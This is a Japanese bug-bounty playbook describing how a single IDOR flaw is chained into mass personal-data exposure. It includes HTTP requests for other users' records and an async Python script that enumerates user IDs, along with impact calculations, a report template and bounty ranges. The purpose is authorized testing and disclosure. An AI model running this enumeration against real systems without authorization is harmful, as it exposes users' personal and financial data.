# 攻撃チェーン: IDOR → 大規模データ漏洩

単一レコードの IDOR (Insecure Direct Object Reference) を起点に、
自動列挙によって大規模なデータ漏洩を達成するチェーン。
インパクトの計算方法と報告テンプレートを含む。

---

## チェーン概要

```
Step 1: IDOR 発見
    │  (単一レコードへの不正アクセス)
    ▼
Step 2: 自動列挙
    │  (IDの範囲特定 + スクリプト化)
    ▼
Step 3: データ集約
    │  (PII, 財務情報, 機密文書)
    ▼
Step 4: インパクト計算
       (影響ユーザー数 × データ種別 = severity)
```

**単体の評価**: 単一レコードの IDOR は P3-P2 (medium-high)
**チェーンの評価**: 全ユーザーのデータが取得可能なら P1 (critical)

---

## Step 1: IDOR 発見

### パターン 1A: 数値ID による直接アクセス

```http
# 正規リクエスト (自分のデータ)
GET /api/users/1337/profile HTTP/1.1
Host: api.target.com
Authorization: Bearer <user_token>

# レスポンス: 200 OK
{
  "id": 1337,
  "name": "Current User",
  "email": "me@example.com",
  "phone": "+1-555-0001"
}

# IDOR テスト (他人のデータ)
GET /api/users/1338/profile HTTP/1.1
Host: api.target.com
Authorization: Bearer <user_token>

# 脆弱な場合: 200 OK + 他人のデータ
{
  "id": 1338,
  "name": "Other User",
  "email": "other@example.com",
  "phone": "+1-555-0002"
}
```

### パターン 1B: ドキュメント/ファイル ID

```http
# アップロードされたファイルへの直接アクセス
GET /api/documents/DOC-00001/download HTTP/1.1
Authorization: Bearer <user_token>

# 脆弱な場合: 他のユーザーのドキュメントがダウンロードされる
```

### パターン 1C: 注文/取引 ID

```http
# 注文詳細の取得
GET /api/orders/ORD-2024-00001 HTTP/1.1
Authorization: Bearer <user_token>

# 脆弱な場合: 他のユーザーの注文 (住所、カード下4桁、商品等) が取得可能
```

### パターン 1D: 組織/テナント ID

```http
# テナント情報の取得
GET /api/organizations/ORG-001/members HTTP/1.1
Authorization: Bearer <user_token>

# 脆弱な場合: 他のテナントの全メンバー一覧が取得可能
```

---

## Step 2: 自動列挙

### IDの範囲特定

```http
# 最新のIDを確認 (自分のアカウント作成で最新IDを取得)
POST /api/register HTTP/1.1
Content-Type: application/json

{"email": "test@attacker.com", "password": "test123"}

# レスポンス: {"id": 15847}
# → ユーザー数は約 15,847 人と推定

# 最古のIDを確認
GET /api/users/1/profile HTTP/1.1
# 200 → ID=1 から存在
```

### 自動列挙スクリプト

```python
#!/usr/bin/env python3
"""IDOR自動列挙スクリプト - PoC用 (最小限のデータのみ取得)"""

import asyncio
import aiohttp
import json
import sys
from datetime import datetime

# 設定
TARGET_URL = "https://api.target.com/api/users/{id}/profile"
AUTH_TOKEN = "Bearer eyJ..."
SAMPLE_SIZE = 100  # PoCには100件で十分
MAX_CONCURRENT = 5  # レートリミットを考慮
OUTPUT_FILE = "idor_poc_results.json"

# PoC用のデータ (最小限)
results = []
stats = {"total_tested": 0, "accessible": 0, "denied": 0, "not_found": 0}

async def check_idor(session, user_id, semaphore):
    async with semaphore:
        url = TARGET_URL.format(id=user_id)
        headers = {"Authorization": AUTH_TOKEN}

        try:
            async with session.get(url, headers=headers) as resp:
                stats["total_tested"] += 1

                if resp.status == 200:
                    data = await resp.json()
                    stats["accessible"] += 1

                    # PoCとして最小限の情報のみ記録
                    results.append({
                        "id": user_id,
                        "has_email": "email" in data,
                        "has_phone": "phone" in data,
                        "has_address": "address" in data,
                        # 実際のデータは記録しない (倫理的配慮)
                    })

                elif resp.status == 403:
                    stats["denied"] += 1
                elif resp.status == 404:
                    stats["not_found"] += 1

        except Exception as e:
            print(f"Error for ID {user_id}: {e}")

        # レートリミット対策
        await asyncio.sleep(0.2)

async def main():
    semaphore = asyncio.Semaphore(MAX_CONCURRENT)

    # ランダムなIDをサンプリング (連続アクセスを避ける)
    import random
    sample_ids = random.sample(range(1, 16000), SAMPLE_SIZE)

    async with aiohttp.ClientSession() as session:
        tasks = [check_idor(session, uid, semaphore) for uid in sample_ids]
        await asyncio.gather(*tasks)

    # 結果出力
    output = {
        "timestamp": datetime.utcnow().isoformat() + "Z",
        "target": TARGET_URL,
        "stats": stats,
        "sample_results": results[:10],  # 最初の10件のみ
        "impact": {
            "estimated_total_users": 15847,
            "sample_access_rate": stats["accessible"] / max(stats["total_tested"], 1),
            "estimated_affected_users": int(15847 * stats["accessible"] / max(stats["total_tested"], 1)),
            "data_types_exposed": ["email", "phone", "address"]
        }
    }

    with open(OUTPUT_FILE, 'w') as f:
        json.dump(output, f, indent=2)

    print(f"Results: {stats}")
    print(f"Access rate: {stats['accessible']}/{stats['total_tested']}")

if __name__ == "__main__":
    asyncio.run(main())
```

### 列挙時の倫理的考慮事項

```
重要: Bug Bounty での列挙は PoC のためだけに行う。

1. 最小限のデータのみ取得する (全レコードをダウンロードしない)
2. ランダムサンプリングで影響度を推定する (連続走査しない)
3. 実際のPIIデータは報告に含めない (存在の有無のみ)
4. レートリミットを守る (過剰な負荷をかけない)
5. 取得したデータは報告後に削除する
```

---

## Step 3: データ集約

### 漏洩データの分類

```
レベル 1: PII (個人識別情報) - severity: high-critical
├── 氏名
├── メールアドレス
├── 電話番号
├── 住所
├── 生年月日
├── 社会保障番号 / マイナンバー
└── パスポート番号

レベル 2: 財務情報 - severity: critical
├── クレジットカード番号 (下4桁でも)
├── 銀行口座番号
├── 取引履歴
├── 残高情報
└── 請求情報

レベル 3: 認証情報 - severity: critical
├── パスワードハッシュ
├── APIキー
├── セッショントークン
├── リカバリーコード
└── 2FAシード

レベル 4: ビジネスデータ - severity: high
├── 内部文書
├── 契約情報
├── 顧客リスト
├── 売上データ
└── 知的財産
```

### データタイプ別のインパクト評価

```
GDPR 対象データ:
  - 個人データの漏洩は 72時間以内の通知義務
  - 最大罰金: 売上の 4% または 2000万ユーロ
  - 報告価値: 非常に高い

HIPAA 対象データ (医療系):
  - 保護対象医療情報 (PHI) の漏洩
  - 罰金: $100-$50,000/件
  - 報告価値: 最高

PCI DSS 対象データ (決済系):
  - カード番号の漏洩
  - PCI DSS 準拠義務違反
  - 報告価値: 非常に高い
```

---

## Step 4: インパクト計算

### 影響度計算フォーマット

```
影響ユーザー数 = 全ユーザー数 × サンプルでのアクセス成功率

例:
- 全ユーザー数: 15,847 (IDの最大値から推定)
- サンプル100件中のアクセス成功率: 95%
- 影響ユーザー数: 15,847 × 0.95 = 15,054

漏洩データ種別:
- メールアドレス: 全レコードに含まれる
- 電話番号: 80% のレコードに含まれる
- 住所: 60% のレコードに含まれる

インパクト:
- 15,054 人のメールアドレスが漏洩
- 12,043 人の電話番号が漏洩
- 9,032 人の住所が漏洩
```

### 報告時のインパクト記述テンプレート

```markdown
## Impact

This vulnerability allows an authenticated attacker to access the personal
data of **all ~15,000 users** on the platform.

### Data Exposed Per User:
| Data Type | Coverage | GDPR Category |
|-----------|----------|---------------|
| Full name | 100% | Personal Data |
| Email address | 100% | Personal Data |
| Phone number | 80% | Personal Data |
| Physical address | 60% | Personal Data |

### Regulatory Impact:
- **GDPR**: This constitutes a personal data breach requiring notification
  to the supervisory authority within 72 hours (Article 33)
- Potential fine: Up to 4% of annual global turnover or EUR 20 million

### Attack Complexity:
- **Authentication required**: Yes (any registered user)
- **Automation**: Fully automatable via simple script
- **Time to extract all data**: ~30 minutes at conservative rate
- **Detection likelihood**: Low (requests appear as normal API calls)

### Business Impact:
- Loss of customer trust
- Regulatory penalties
- Potential class action lawsuits
- Competitive intelligence leak
```

---

## 仮説エンジンでの活用

### チェーン候補の検出条件

以下の仮説が存在する場合、このチェーンテンプレートを適用:

1. **IDOR** (カテゴリ a) が confirmed
2. IDORで取得されるデータに以下が含まれる:
   - PII (メールアドレス、電話番号、住所)
   - 財務情報 (カード番号、取引履歴)
   - 認証情報 (APIキー、トークン)
3. IDが列挙可能 (数値連番、推測可能なパターン)

### インパクトの増幅条件

- ユーザー数が多い → インパクト大
- PIIの種類が多い → インパクト大
- 規制対象データ (GDPR, HIPAA, PCI DSS) → インパクト大
- 自動化が容易 → 攻撃の実現可能性が高い
- レートリミットなし → 短時間で全データ取得可能

### severity 判定ガイドライン

```
全ユーザーの PII がアクセス可能:
  → Critical (P1)
  → Bounty: $5,000-$20,000+

特定グループのユーザーの PII がアクセス可能:
  → High (P2)
  → Bounty: $2,000-$10,000

単一ユーザーの PII がアクセス可能 (ただしIDが推測困難):
  → Medium (P3)
  → Bounty: $500-$2,000

公開情報のみがアクセス可能:
  → Low (P4)
  → Bounty: $100-$500
```
